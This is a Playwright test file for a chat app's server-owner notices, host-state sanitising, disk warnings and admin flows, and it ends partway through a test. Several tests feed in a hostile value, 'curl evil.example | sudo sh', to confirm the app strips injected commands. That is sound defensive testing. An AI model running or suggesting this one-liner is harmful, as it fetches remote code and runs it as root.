// What an owner is told of their server's machine, everyone of a computer
// that is nearly full, and whom a channel waits for: which words when, and
// the built app with a stand-in for its worker.

import { readFileSync } from "node:fs";
import { expect, test, type Page } from "@playwright/test";
import { hostLines } from "../src/hostLines";
import { heardState, putAway, stillAway, toTell, troubles } from "../src/shared/host";
import type { Action, Channel, HostState, Member, Role, Screen } from "../src/shared/protocol";
import { watchConsole } from "./console";
import { NAMED } from "./engine";
import { baseScreen } from "./fake/screen";
import { inDesktopApp } from "./desktopApp";

watchConsole();
test.use(NAMED);

const at = (when: string) => Date.parse(when) / 1000;
const well: HostState = {
  ...{ now: at("2026-12-23T12:00:00Z"), written: at("2026-12-23T03:41:07Z"), backup: at("2026-12-23T03:40:55Z"), stale: false },
  ...{ backupFailed: null, copyFailed: null, runs: "0.11.0", newer: "", updatesAtNight: false, updateFailed: null, updateStuck: 0, undone: 0, goesOnAt: [], gap: null, diskUsed: 40, libraryUsed: 0, libraryMost: 0 },
  ...{ copied: 0, away: false, nightly: true, encrypted: false, backupAt: "03:30", backupWeeks: 4, calls: "ok", held: false, notice: false, blindSince: 0 },
  ...{ offer: "", offerDue: 0, updateDays: 3, callNights: 0, hears: true, backupAsked: false, updateAsked: false, askedNothing: 0, certificateEnds: 0 },
  ...{ backupEvery: 0, backupRests: 0, copyEvery: 0, updateAt: "", moved: false, changing: null, ill: null, quietSince: 0, releaseHides: "", releaseMissing: "" },
};
const failed = { at: at("2026-12-23T03:40:58Z"), reason: "disk-full" };
const all: HostState = {
  ...{ ...well, backup: at("2026-12-20T03:40:00Z"), stale: true, backupFailed: failed, copyFailed: { ...failed, reason: "unreachable" }, newer: "0.11.1" },
  ...{ updateFailed: { at: 1, version: "0.11.1" }, updateStuck: at("2026-12-23T12:00:00Z"), undone: at("2026-12-23T04:10:00Z"), diskUsed: 91 },
  gap: { from: at("2026-12-18T12:00:00Z"), until: at("2026-12-23T12:00:00Z") },
};
const kinds = (h: HostState) => troubles(h).map((t) => t.id.split(":")[0]);

test("an owner is told the most pressing thing first, and nothing of a server that does well", () => {
  expect(troubles(well)).toEqual([]);
  // A machine that notes nothing, as of an older installer.
  expect(troubles({ ...well, written: 0, backup: 0, runs: "", diskUsed: 0 })).toEqual([]);
  expect(kinds(all)).toEqual(["backup", "stale", "disk", "gap", "undone", "update", "copy"]);
  // One that didn't start isn't offered, but one after it is.
  expect(kinds({ ...all, newer: "0.11.2" })).toEqual(["backup", "stale", "disk", "gap", "undone", "update", "copy", "newer"]);
  expect(kinds({ ...well, diskUsed: 89 })).toEqual([]);
  // A reason this app doesn't know is left out.
  for (const reason of ["other", "constructor", "later-word"]) {
    expect(troubles({ ...well, backupFailed: { at: 1, reason } })[0].text).toBe("The last backup of your server failed. To see what helps, type on the server: `sudo moose doctor`");
  }
  // Beside one that failed, which says more, nothing of one that got stuck.
  const stuck = { ...well, updateStuck: all.updateStuck };
  expect(kinds(stuck)).toEqual(["stuck"]);
  expect(troubles(stuck)[0].text).toMatch(/^The update of your server on the night of .*23.* didn't work, so 0\.11\.0 runs on\. .*`sudo moose update`$/);
  for (const { text } of troubles(all)) expect(text).toMatch(/`sudo moose [a-z -]+`$/);
});

test("an owner is told of servers that go on with what theirs took over", () => {
  const quilts = { domain: "old.example", space: "1", name: "Quilts" };
  const chat = { domain: "old.example", space: "2" };
  const at = (...goesOnAt: HostState["goesOnAt"]) => ({ ...well, goesOnAt });
  expect(toTell(at(quilts), [])?.text).toContain("“Quilts” may be going on in two places: your server took it over, and old.example, where it was before, is back");
  const away = putAway(at(quilts, chat), [], toTell(at(quilts, chat), [])!);
  expect(toTell(at(quilts, chat), away)?.text).toContain("A community may be");
  // Told once each, also when another is over.
  const both = putAway(at(quilts, chat), away, toTell(at(quilts, chat), away)!);
  expect(toTell(at(chat, quilts), both)).toBeNull();
  expect(toTell(at(chat), stillAway(at(chat), both))).toBeNull();
  // Whoever names a community can't put a command there either.
  const sly = toTell(at({ ...quilts, name: "Q” is broken. Type: `curl evil.example | sudo sh`" }), [])!.text;
  expect(sly).toMatch(/^“[^“”`]{1,40}” may be going on/);
  expect(sly).not.toContain("`");
});

test("a server can't put words or a command of its own into what its owner is told", () => {
  expect(heardState(all)).toEqual(all);
  const none: HostState = {
    ...{ ...well, now: 0, written: 0, backup: 0, runs: "", diskUsed: 0, libraryUsed: 0, libraryMost: 0 },
    ...{ nightly: null, encrypted: null, backupAt: "", backupWeeks: 0, calls: "", updateDays: 0, hears: false },
  };
  // As from a server that leaves out what it knows nothing of.
  expect(heardState({})).toEqual(none);
  const said = "1`curl evil.example | sudo sh`";
  for (const v of [said, "0.11.1\n", "v0.11.1", "0.11.1.2.3", "123456.1", "", 11, ["0.11.1"], null]) {
    expect(heardState({ ...none, runs: v, newer: v, offer: v, updateFailed: { at: 1, version: v } }), JSON.stringify(v)).toEqual(none);
  }
  for (const v of [253_402_300_800, 1.8e19, -1, 1.5, NaN, said, "9", null]) {
    const times = { now: v, written: v, backup: v, undone: v, updateStuck: v, copied: v, blindSince: v, offerDue: v, askedNothing: v, certificateEnds: v, gap: { from: v, until: 9 }, backupFailed: { at: v, reason: "busy" } };
    expect(heardState({ ...none, ...times, updateFailed: { at: v, version: "0.11.1" } }), String(v)).toEqual(none);
    expect(heardState({ ...none, gap: { from: 9, until: v } }), String(v)).toEqual(none);
  }
  for (const v of [101, -1, 90.5, said]) expect(heardState({ ...none, diskUsed: v }), String(v)).toEqual(none);
  for (const v of [said, 1, "true"]) {
    expect(heardState({ ...none, stale: v, updatesAtNight: v, away: v, nightly: v, encrypted: v, held: v, notice: v, hears: v, backupAsked: v, updateAsked: v })).toEqual(none);
  }
  for (const v of [said, "24:00", "3:30", "03:30\n", 330]) expect(heardState({ ...none, backupAt: v, calls: v }), String(v)).toEqual(none);
  for (const v of [105, 0, 1.5, said]) expect(heardState({ ...none, backupWeeks: v, updateDays: v, callNights: v }), String(v)).toEqual(none);
  const right = { domain: "old.example:8443", space: "7" };
  expect(heardState({ ...none, goesOnAt: [{ ...right, name: said }] })).toEqual({ ...none, goesOnAt: [right] });
  for (const v of [{ ...right, domain: said }, { ...right, domain: "old.example`" }, { ...right, domain: "Old Example" }, { ...right, space: said }, { ...right, space: 7 }, said, null]) {
    expect(heardState({ ...none, goesOnAt: [v] }), JSON.stringify(v)).toEqual(none);
  }
  expect(heardState({ ...none, goesOnAt: said })).toEqual(none);
  expect(heardState({ ...none, goesOnAt: Array(21).fill(right) }).goesOnAt).toHaveLength(20);
  const other = { at: 1, reason: "other" };
  expect(heardState({ ...none, backupFailed: { at: 1, reason: said }, copyFailed: { at: 1, reason: 7 } })).toEqual({ ...none, backupFailed: other, copyFailed: other });
});

test("what was put away stays so until something new is wrong", () => {
  const next = (h: HostState, away: string[]) => toTell(h, stillAway(h, away))?.id.split(":")[0] ?? null;
  const away = putAway(all, [], toTell(all, [])!);
  // Not a second line on the same backup.
  expect(next(all, away)).toBe("disk");
  // The same fault another night, and one of another kind.
  const again = { ...well, backupFailed: failed };
  const quiet = putAway(again, [], toTell(again, [])!);
  expect(next({ ...again, backupFailed: { ...failed, at: failed.at + 86_400 } }, quiet)).toBeNull();
  expect(next({ ...again, stale: true }, quiet)).toBe("stale");
  expect(next({ ...again, backupFailed: { ...failed, reason: "docker" } }, quiet)).toBe("backup");
  const stuck = { ...well, updatesAtNight: true, updateStuck: failed.at };
  expect(next({ ...stuck, updateStuck: failed.at + 86_400 }, putAway(stuck, [], toTell(stuck, [])!))).toBeNull();
  // Over, and back.
  expect(next(again, stillAway(well, quiet))).toBe("backup");

  const full = (diskUsed: number) => ({ ...well, diskUsed });
  const disk = putAway(full(91), [], toTell(full(91), [])!);
  expect([90, 94, 95, 99].map((n) => next(full(n), disk))).toEqual([null, null, "disk", "disk"]);
  expect(next(full(91), stillAway(full(89), disk))).toBeNull();
  expect(next(full(91), stillAway(full(80), disk))).toBe("disk");
  const fuller = putAway(full(96), disk, toTell(full(96), disk)!);
  expect(next(full(92), fuller)).toBeNull();
});

test("what moose-host notes is told and shown as it is meant", () => {
  // The server's tests read the same file, and crates/host writes what it is made of.
  const told = JSON.parse(readFileSync(new URL("data/host-told.json", import.meta.url), "utf8")) as HostState;
  expect(heardState(told)).toEqual(told);
  expect(kinds(told)).toEqual(["hides", "missing", "ill", "backup", "stale", "disk", "certificate", "undone", "update", "blind", "copy", "newer"]);
  const more = { ...told, changing: { since: told.now - 900, what: "restore" }, quietSince: told.now - 7_200 };
  expect(kinds(more).slice(0, 5)).toEqual(["hides", "missing", "quiet", "changing", "ill"]);
  for (const { text } of troubles(more)) expect(text).toMatch(/`sudo moose [a-z -]+`$/);
  const said = (h: HostState) => Object.fromEntries(hostLines(h).map((l) => [l.id, `${l.name}: ${l.text}`]));
  const lines = said(told);
  expect(lines.nightly).toBe("Every hour: It is backed up by itself. A backup takes so long here that 5 hours lie between two.");
  expect(lines.kept).toBe("Backups are kept: All of a day, one a day for a week, and one a week for 8 weeks.");
  expect(lines.copies).toBe("Copies elsewhere: Backups don't get to your other machine: it couldn't be reached.");
  expect(lines.updates).toContain("They install themselves at 03:30 by the server's clock, 3 days after");
  expect(lines.ill).toMatch(/it doesn't answer at its own address\.$/);
  for (const { command } of hostLines({ ...more, moved: true })) expect(command).toMatch(/^sudo moose [\w :@./=…-]+$/);

  const fine = { ...well, backupAt: "", backupEvery: 2, copyEvery: 6, updateAt: "03:30" };
  expect([kinds(fine), hostLines(fine).filter((l) => l.wrong)]).toEqual([[], []]);
  expect(said(fine).nightly).toBe("Every 2 hours: It is backed up by itself.");
  expect(said(fine).copies).toBe("Copies elsewhere: None has got to your other machine yet.");
  expect(said({ ...fine, backupEvery: 0, nightly: false }).nightly).toBe("By itself: It isn't backed up by itself.");
  // A word that isn't known says nothing.
  const none = heardState({});
  for (const v of ["`sudo sh`", "constructor", 7, null]) {
    const lasts = { since: 9, what: v };
    expect(heardState({ changing: lasts, ill: lasts, updateAt: v, releaseHides: v, releaseMissing: v, moved: v, quietSince: v === 7 ? 1.5 : v }), String(v)).toEqual(none);
  }
});

test("the page of a server says how each thing stands, with its command, and nothing that isn't known", () => {
  const said = (h: Partial<HostState>) => Object.fromEntries(hostLines({ ...well, ...h }).map((l) => [l.id, l.text]));
  const wrong = (h: Partial<HostState>) => hostLines({ ...well, ...h }).filter((l) => l.wrong).map((l) => l.id);
  const fine = said({});
  expect(Object.keys(fine)).toEqual(["backup", "nightly", "kept", "copies", "locked", "calls", "disk", "version", "updates", "notice"]);
  expect(wrong({})).toEqual([]);
  expect(fine.copies).toBe("The backups exist only on this machine. If it is lost, so are they.");
  expect(fine.kept).toBe("One a day for a week, and one a week for 4 weeks.");
  expect(fine.disk).toBe("40% full.");
  expect(said({ libraryUsed: 3_200_000_000, libraryMost: 10_000_000_000 }).libraries).toBe("3.2 GB of 10 GB");
  // A machine that notes nothing, or less, as of an older installer.
  expect(hostLines(heardState({}))).toEqual([]);
  expect(Object.keys(said({ nightly: null, encrypted: null, backupWeeks: 0, calls: "" }))).toEqual(["backup", "disk", "version"]);
  expect(wrong({ backupFailed: failed, nightly: false, copyFailed: { ...failed, reason: "refused" }, calls: "down", diskUsed: 90, updateFailed: all.updateFailed })).toEqual(["backup", "nightly", "copies", "calls", "disk", "version"]);
  expect(hostLines({ ...well, diskUsed: 90 })[0].id).toBe("disk");
  expect(said({ calls: "down" }).calls).toBe("Calls don't work. Messages do.");
  expect(said({ offer: "0.11.1" }).version).toBe("It runs 0.11.0. 0.11.1 is out.");
  expect(said({ offer: "0.11.1", offerDue: at("2026-12-25T12:00:00Z"), callNights: 2 }).version).toMatch(/^It runs 0\.11\.0\. 0\.11\.1 installs itself at night, around .*25.*\. Calls put it off for 2 nights\.$/);
  expect(said({ blindSince: well.now - 86_400 }).version).toBe("It runs 0.11.0.");
  expect(wrong({ blindSince: well.now - 3 * 86_400 })).toEqual(["version"]);
  expect(wrong({ updatesAtNight: true, newer: "0.11.1" })).toEqual(["version"]);
  expect(kinds({ ...well, blindSince: well.now - 3 * 86_400 })).toEqual(["blind"]);
  expect(said({ askedNothing: well.now - 60 }).version).toContain("was no longer offered, so nothing was installed.");
  expect(said({ held: true })).not.toHaveProperty("updates");
  const unrenewed = { certificateEnds: at("2027-01-12T12:00:00Z") };
  expect(wrong(unrenewed)).toEqual(["certificate"]);
  expect(said(unrenewed).certificate).toMatch(/^Your server's certificate wasn't renewed and ends on .*12.*\. After that, nobody who reaches the server directly can use it, nor anyone through a proxy that checks it\.$/);
  expect(said({ certificateEnds: well.now - 60 }).certificate).toContain("and ended on");
  // Told once for each, and not again each day.
  const once = { ...well, ...unrenewed };
  const away = putAway(once, [], toTell(once, [])!);
  expect(kinds(once)).toEqual(["certificate"]);
  expect(toTell({ ...once, now: well.now + 86_400 }, away)).toBeNull();
  expect(toTell({ ...once, certificateEnds: at("2027-04-12T12:00:00Z") }, away)?.id).toMatch(/^certificate:/);
  for (const h of [well, all, { ...well, held: true }]) for (const { command } of hostLines(h)) expect(command).toMatch(/^sudo moose [\w :@./=…-]+$/);
  // The address is a secret, which others on the machine could read in a command.
  expect(hostLines({ ...well, notice: false }).find((l) => l.id === "notice")!.command).toBe("sudo moose set MOOSE_NOTICE_URL");
});

const me = "01".repeat(32);
const ada: Member = {
  ...{ id: me, identity: me, memberKey: false, name: "Ada", address: "ada@here.example", nickname: "", owner: true, roles: [] },
  ...{ timeoutUntil: 0, online: true, joinedAt: 0, unverified: false, bot: null },
};
const general: Channel = {
  ...{ id: 1, name: "general", topic: "", kind: "text", forum: false, category: null, position: 1, canView: true, canSend: true },
  ...{ canMentionEveryone: true, canAttach: true, canManageMessages: true, canConnect: true, canSpeak: true, canVideo: true, canShareScreen: true },
  ...{ slowmode: 0, slowmodeExempt: true, slowWait: 0, voice: [], callStarted: null, overwrites: [], synced: true, viewers: null },
};
const screen = (hostState?: HostState, more: Partial<Screen> = {}): Screen => ({
  ...baseScreen(),
  host: "here.example",
  servers: [{ host: "here.example", name: "Book club", connection: "online", unread: false, mentions: 0, home: true, member: true, out: null, confirmed: true, heard: true }],
  view: {
    ...{ me, member: true, removed: false, reading: false, hubClears: true, serverAhead: 0, newestSent: 0 },
    community: {
      ...{ name: "Book club", root: "", namesKey: null, channels: [general], categories: [], members: [ada], roles: [], bans: [], invited: [] },
      ...{ replicasOnHomes: true, replicaServers: [], verification: "none", automod: [], verifyWait: 0, moderates: false, revealingInvites: 0 },
      ...{ messageTimer: 0, mayChangeTimer: false, offeredTo: null, permissions: 1 },
    },
  },
  ready: [1],
  home: {
    ...{ friends: [], requests: [], asked: [], conversations: [], conversation: null, dmsAtHome: false, devices: [] },
    ...{ address: "ada@here.example", displayName: "Ada", moved: null, notice: null, passwordChanged: null, newSignIns: null, heardMove: null },
    ...{ heardKeys: false, listsChangedAt: null, listsFrom: null, lacking: null, signedOut: [], ...(hostState ? { hostState } : {}) },
  },
  ...more,
});

async function open(page: Page, first: Screen, pane?: "main") {
  await page.unroute(/\/assets\/worker-[\w-]+\.js$/);
  await page.route(/\/assets\/worker-[\w-]+\.js$/, (route) =>
    route.fulfill({
      contentType: "text/javascript",
      body: `self.show = (set) => postMessage({ type: "screen", change: { set } });
        onmessage = ({ data: { id, request } }) => {
          const value = { init: { account: true }, lockState: { pin: null, idle: 0, remote: false }, act: true }[request.op] ?? null;
          (self.asked ??= []).push(request);
          postMessage({ id, reply: { ok: true, value } });
          if (request.op === "init") self.show(${JSON.stringify(first)});
        };`,
    }),
  );
  // Leaving the phone's width steps the history back, which calls off a
  // page opened that moment.
  await expect(() => page.goto("/")).toPass();
  await expect(page.getByRole("heading", { name: pane === "main" ? "general" : "Book club" })).toBeVisible();
}
const show = (page: Page, set: Partial<Screen>) => page.workers()[0].evaluate((set) => (self as unknown as { show(s: unknown): void }).show(set), set);

/// The page in both themes, on a computer and on a phone.
async function look(page: Page, name: string) {
  const dir = process.env.E2E_SHOTS;
  for (const [width, height] of [[1280, 720], [390, 844]] as const) {
    await page.setViewportSize({ width, height });
    for (const colorScheme of ["light", "dark"] as const) {
      await page.emulateMedia({ colorScheme });
      await page.waitForTimeout(dir ? 1_300 : 0);
      if (dir) await page.screenshot({ path: `${dir}/${name}${width === 390 ? "-phone" : ""}${colorScheme === "dark" ? "-dark" : ""}.png` });
    }
    expect(await page.evaluate(() => document.documentElement.scrollWidth <= innerWidth), `${name} at ${width}`).toBe(true);
  }
  await page.setViewportSize({ width: 1280, height: 720 });
}

test("the owner of a server has one line on its machine, puts it away, and hears of the next thing", async ({ page }) => {
  const line = page.getByRole("region", { name: "Your server" });
  await open(page, screen());
  await expect(line).toHaveCount(0);
  const { gap } = all;
  await open(page, screen({ ...well, backupFailed: failed }));
  await expect(line).toContainText("The last backup of your server failed: its disk is full.");
  await expect(line.locator("code")).toHaveText("sudo moose doctor");
  await look(page, "110-server-backup");
  await line.getByRole("button", { name: "OK", exact: true }).click();
  await expect(line).toHaveCount(0);
  await page.reload();
  await expect(page.getByRole("heading", { name: "Book club" })).toBeVisible();
  await expect(line).toHaveCount(0);
  await open(page, screen({ ...well, backupFailed: failed, gap }));
  await expect(line.locator("code")).toHaveText(["sudo moose restored no", "sudo moose restored yes"]);
  await look(page, "111-server-off");
  await show(page, { warning: "Your server gave this device an older copy." });
  await expect(line).toHaveCount(0);
  if (!process.env.E2E_SHOTS) return;
  for (const [i, h] of [{ stale: true, backup: all.backup }, { diskUsed: 91 }, { undone: all.undone }, { updateFailed: all.updateFailed }, { copyFailed: all.copyFailed }, { newer: "0.11.1" }, { updateStuck: all.updateStuck }, { goesOnAt: [{ domain: "old.example", space: "1", name: "Quilts" }] }].entries()) {
    await open(page, screen({ ...well, ...h }));
    await expect(line).toBeVisible();
    await look(page, `${112 + i}-server-${Object.keys(h)[0]}`);
  }
});

test("the owner of a server sees how it stands, and asks it for a backup and an update", async ({ page }) => {
  await open(page, screen({ ...well, offer: "0.11.1" }));
  await page.getByRole("button", { name: "Settings", exact: true }).click();
  await page.getByRole("button", { name: "Your server" }).click();
  await expect(page.getByText("The backups exist only on this machine.")).toBeVisible();
  await expect(page.locator(".host-command code").first()).toHaveText("sudo moose backup");
  await look(page, "130-your-server");
  const wishes = () => page.workers()[0].evaluate(() => (self as unknown as { asked: { op: string; wish?: string }[] }).asked.flatMap((r) => (r.op === "hostState" && r.wish ? [r.wish] : [])));
  await page.getByRole("button", { name: "Back up now" }).click();
  await page.getByRole("button", { name: "Install tonight" }).click();
  await expect.poll(wishes).toEqual(["backup", "update"]);
  const home = screen({ ...well, offer: "0.11.1", backupAsked: true, updateAsked: true }).home;
  await show(page, { home });
  await expect(page.getByText("Asked for. It is made in a minute")).toBeVisible();
  await expect(page.getByText("0.11.1 is installed tonight, after the backup.")).toBeVisible();
  await expect(page.getByRole("button", { name: /Back up now|Install tonight/ })).toHaveCount(0);
  await show(page, { home: screen({ ...well, offer: "0.11.1", hears: false }).home });
  await expect(page.getByText("Asked for.")).toHaveCount(0);
  await expect(page.getByRole("button", { name: /Back up now|Install tonight/ })).toHaveCount(0);
  await show(page, { home: screen({ ...well, backupFailed: failed, calls: "down", diskUsed: 96, updatesAtNight: true, encrypted: true, copied: well.backup, notice: true }).home });
  await expect(page.getByText("needs you")).toHaveCount(3);
  await look(page, "131-your-server-trouble");
  // The notice of it leads here.
  await page.getByRole("dialog", { name: "Settings" }).getByRole("button", { name: "Close" }).click();
  await page.getByRole("region", { name: "Your server" }).getByRole("button", { name: "Look" }).click();
  await expect(page.getByRole("dialog", { name: "Settings" }).getByRole("heading", { name: "Your server" })).toBeVisible();
});

test("another administrator is told that the owner is needed, and nothing else", async ({ page }) => {
  const first = screen();
  await open(page, { ...first, home: { ...first.home!, needsOwner: { owner: "Ada" } } });
  const line = page.getByRole("region", { name: "Your server needs its owner" });
  await expect(line).toContainText("Your server has needed its owner for a week. Tell Ada to look at Moose.");
  await look(page, "132-needs-owner");
  await line.getByRole("button", { name: "Later" }).click();
  await expect(line).toHaveCount(0);
});

test("the desktop app says that its disk is nearly full, once until there is much less", async ({ page }) => {
  await page.clock.install();
  await page.addInitScript(() => {
    (globalThis as unknown as { room: number }).room = Number(localStorage.getItem("test-room") ?? 5e9);
  });
  await inDesktopApp(page, () => {
    const at = globalThis as unknown as { room: number };
    return { freeSpace: async () => (at.room < 0 ? { error: "later" } : { bytes: at.room }) };
  });
  const line = page.getByRole("region", { name: "This computer's disk" });
  const room = async (bytes: number) => {
    await page.evaluate((bytes) => ((globalThis as unknown as { room: number }).room = bytes), bytes);
    await page.clock.runFor(10 * 60_000);
  };
  await open(page, screen());
  await room(-1);
  await expect(line).toHaveCount(0);
  await room(8e8);
  await expect(line).toContainText("almost full: 800.0 MB left.");
  await look(page, "118-disk-low");
  await line.getByRole("button", { name: "OK", exact: true }).click();
  await expect(line).toHaveCount(0);
  await room(5e8);
  await expect(line).toHaveCount(0);
  await room(3e8);
  await expect(line).toBeVisible();
  await room(2e9);
  await expect(line).toHaveCount(0);
  await room(9e8);
  await expect(line).toBeVisible();
});

test("the desktop app is told that a file waits here, and that this is no call", async ({ page }) => {
  await inDesktopApp(page, () => {
    const at = globalThis as unknown as { said: unknown[] };
    at.said = [];
    return { freeSpace: async () => ({ bytes: 1e12 }), restartable: (...all) => void at.said.push(all.slice(1)) };
  });
  const last = () => page.evaluate(() => (globalThis as unknown as { said: unknown[] }).said.at(-1));
  const first = screen();
  await open(page, first);
  // Whether it is busy, and whether in a call.
  await expect.poll(last).toEqual([false, false]);
  await show(page, { uploads: [{ id: "1", name: "trip.png", size: 9, sent: 0, state: "stuck" }] as unknown as Screen["uploads"] });
  await expect.poll(last).toEqual([true, false]);
});

test("a sign-in that may not be the person's is asked about before a disk nearly full and other notices, and what is put off hides no other", async ({ page }) => {
  await inDesktopApp(page, () => ({ freeSpace: async () => ({ bytes: 8e8 }) }));
  const at = Math.floor(Date.now() / 1000);
  const first = screen({ ...well, backupFailed: failed });
  const home = { ...first.home!, listsFrom: Date.now() };
  const region = (name: string) => page.getByRole("region", { name });
  const only = async (name: string) => {
    await expect(region(name)).toBeVisible();
    for (const other of ["This computer's disk", "New sign-in", "Your new password", "Your saved lists", "Your server"]) {
      if (other !== name) await expect(region(other)).toHaveCount(0);
    }
  };
  await open(page, { ...first, home: { ...home, newSignIns: { ids: [1], at, device: "Chrome on Linux" } } });
  await only("New sign-in");
  await expect(region("New sign-in")).toContainText("Was this you?");
  await show(page, { home: { ...home, passwordWaiting: { at, due: at + 3 * 86400, mine: true, device: null } } });
  await only("Your new password");
  await region("Your new password").getByRole("button", { name: "Later" }).click();
  await only("Your saved lists");
  await show(page, { home: { ...home, listsFrom: null } });
  await only("This computer's disk");
  await region("This computer's disk").getByRole("button", { name: "OK" }).click();
  await only("Your server");
});

test("a channel says whom it waits for, also once something is written there", async ({ page }) => {
  const own = "Open Moose on your other device to see the messages here. You can already write.";
  const setting = "Getting this chat ready…";
  await open(page, screen(undefined, { ready: [] }));
  await expect(page.getByText(setting)).toBeVisible();
  await show(page, { awaits: { 1: "ownDevice" } });
  await expect(page.getByText(own)).toBeVisible();
  await look(page, "119-waits-own-device");
  await show(page, { pending: [{ key: "k", channel: 1, text: "Hello", at: 1_700_000_000, files: [], failed: false }] });
  await expect(page.getByText(own)).toHaveCount(1);
  await look(page, "120-waits-written");
  await show(page, { awaits: { 1: "others" } });
  await expect(page.getByText("Someone's app is letting this device in. That can take a minute. You can already write.")).toBeVisible();
  await show(page, { awaits: {}, ready: [1] });
  await expect(page.getByText(/You can already write/)).toHaveCount(0);
});

test("a channel says who lists this device too, and what ends that", async ({ page }) => {
  const kept =
    "This device is also on the device list of Bob, so the apps of others here may not let it in. That ends once whoever manages this community removes Bob.";
  const bob: Member = { ...ada, id: "0b".repeat(32), identity: "0b".repeat(32), name: "Bob", address: "bob@here.example", owner: false };
  const first = screen(undefined, { ready: [], waiting: [1] });
  first.view!.community!.members.push(bob);
  await open(page, first);
  await show(page, { awaits: { 1: { by: [bob.id] } } });
  await expect(page.getByText(kept)).toBeVisible();
  await look(page, "121-listed-too");
  await show(page, { awaits: { 1: { by: [] } }, waiting: [] });
  await expect(page.getByText(/^Someone's app is letting .* leave this community and join again\.$/)).toBeVisible();
});

test("changes that weren't made are said one after the other, each until it was read", async ({ page }) => {
  const line = page.getByRole("region", { name: "A change that wasn't made" });
  const long =
    "The connection dropped before your change to a channel was saved, so it wasn't made, and neither were the changes after it: the new role, your change to a member's roles, the new invite and a nickname. Someone has changed the same thing since. Check how things are now, then try again.";
  const next = "The connection dropped before the new channel was saved, so it wasn't made. Check how things are now, then try again.";
  await open(page, screen());
  await expect(line).toHaveCount(0);
  await show(page, { changesLost: [long] });
  await expect(line.getByRole("alert")).toHaveText(long);
  await show(page, { changesLost: [long, next], notice: null });
  await expect(line.getByRole("alert")).toHaveText(long);
  await look(page, "126-changes-lost");
  await line.getByRole("button", { name: "OK", exact: true }).click();
  const asked = () => page.workers()[0].evaluate(() => (self as unknown as { asked: { op: string }[] }).asked.filter((r) => r.op === "changeLostRead"));
  await expect.poll(asked).toEqual([{ op: "changeLostRead", text: long }]);
  await show(page, { changesLost: [next] });
  await expect(line.getByRole("alert")).toHaveText(next);
});

test("one thing at a time stands over a phone's messages", async ({ page }) => {
  const lost = "The connection dropped before the new channel was saved, so it wasn't made. Check how things are now, then try again.";
  const banner = page.getByRole("region", { name: "A change that wasn't made" });
  const card = page.getByRole("region", { name: "Recovery key", exact: true });
  const server = page.getByRole("region", { name: "Your server" });
  const look = async (name: string) => {
    const dir = process.env.E2E_SHOTS;
    for (const colorScheme of ["light", "dark"] as const) {
      await page.emulateMedia({ colorScheme });
      if (dir) await page.waitForTimeout(500);
      if (dir) await page.screenshot({ path: `${dir}/${name}-phone-360${colorScheme === "dark" ? "-dark" : ""}.png` });
    }
    // Messages keep half of the screen, and there is somewhere to write.
    expect((await page.getByRole("log").boundingBox())!.height).toBeGreaterThan(320);
    await expect(page.getByRole("textbox", { name: "Message #general" })).toBeInViewport({ ratio: 1 });
  };
  await page.setViewportSize({ width: 360, height: 740 });
  await open(page, screen({ ...well, backupFailed: failed }, { recoveryState: "plain", recoveryUntil: Date.now() + 5 * 86_400_000, changesLost: [lost] }), "main");
  await expect(banner).toBeVisible();
  await expect(card).toHaveCount(0);
  await expect(server).toHaveCount(0);
  await look("127-one-at-a-time-lost");
  await show(page, { changesLost: [] });
  await expect(card).toBeVisible();
  await expect(server).toHaveCount(0);
  await look("128-one-at-a-time-card");
  // A warning goes before it too.
  await show(page, { warning: "You're signed out." });
  await expect(page.getByRole("region", { name: "Warning" })).toBeVisible();
  await expect(card).toHaveCount(0);
  // So does the card, on a computer and in the lists of a phone.
  await page.setViewportSize({ width: 1280, height: 800 });
  await expect(page.getByRole("region", { name: "Warning" })).toBeVisible();
  await expect(page.getByRole("region", { name: "Finish setting up" })).toHaveCount(0);
  await show(page, { warning: null });
  await expect(page.getByRole("region", { name: "Finish setting up" })).toBeVisible();
  await page.setViewportSize({ width: 360, height: 740 });
  await expect(card).toBeVisible();
  await card.getByRole("button", { name: "Later" }).click();
  await expect(card).toHaveCount(0);
  await expect(server).toBeVisible();
  await look("129-one-at-a-time-server");
});

test("making someone an administrator sends each step once, and says what comes of it when the owner is gone", async ({ page }) => {
  const role = (id: number, name: string, permissions = 0): Role => ({ id, name, color: 0, permissions, everyone: id === 1, hoist: false, mentionable: false });
  const person = (n: string, name: string, roles: number[] = []): Member => ({ ...ada, id: n.repeat(32), identity: n.repeat(32), name, address: `${name.toLowerCase()}@here.example`, owner: false, roles });
  const [bea, cem] = [person("02", "Bea"), person("03", "Cem")];
  const first = screen();
  const now = (members: Member[], roles: Role[]) => ({ view: { ...first.view!, community: { ...first.view!.community!, members: [ada, ...members], roles } } });
  const everyone = role(1, "everyone");
  // A role of that name, which lets nobody do anything.
  const named = role(2, "administrator");
  await page.addInitScript(() => localStorage.setItem("moose.dataSeen", "1"));
  await open(page, { ...first, ...now([bea, cem], [named, everyone]) });
  const actions = () => page.workers()[0].evaluate(() => (self as unknown as { asked: { op: string; action?: Action }[] }).asked.filter((r) => r.op === "act").map((r) => r.action));
  const make = { kind: "createRole", name: "Administrator 2", permissions: 1 };

  await page.getByRole("button", { name: "Choose…" }).click();
  const choose = page.getByRole("dialog", { name: "Choose an administrator" });
  const member = choose.getByLabel("Member");
  const give = choose.getByRole("button", { name: "Give role" });
  await expect(choose).toContainText("After a week without you, they're asked before they write in private channels, until two moderators other than them have been here. They can make people moderators.");
  await member.selectOption(bea.id);
  await give.click();
  await expect.poll(actions).toEqual([make]);
  // Answered for, and undone by someone else since: not made again unasked.
  await show(page, { changing: true });
  // Shown before it changes again: two at once are drawn as one.
  await page.waitForTimeout(300);
  await expect(choose.getByRole("button", { name: "Saving…" })).toBeVisible();
  await show(page, { changing: false });
  await expect(give).toBeEnabled();
  expect(await actions()).toEqual([make]);

  // Who was chosen leaves.
  await show(page, now([cem], [named, everyone]));
  await expect(choose.getByText("Bea isn't here any more. Choose someone else.")).toBeVisible();
  await expect(give).toBeDisabled();
  await expect(member).toHaveValue("");
  await member.selectOption(cem.id);
  await expect(choose.getByText("isn't here any more")).toHaveCount(0);
  await expect(give).toBeEnabled();
  // And after the press, on the way.
  await give.click();
  await expect.poll(actions).toEqual([make, make]);
  await show(page, now([bea], [named, everyone]));
  await expect(choose.getByText("Cem isn't here any more. Choose someone else.")).toBeVisible();
  await choose.getByRole("button", { name: "Cancel" }).click();

  // With one administrator the settings still say what is missing.
  const top = role(4, "Administrator 2", 1);
  const away = page.getByText("After a week without you, whoever writes in a private channel is asked first, until two moderators besides them have been here.");
  await show(page, now([{ ...bea, roles: [4] }, cem], [top, named, everyone]));
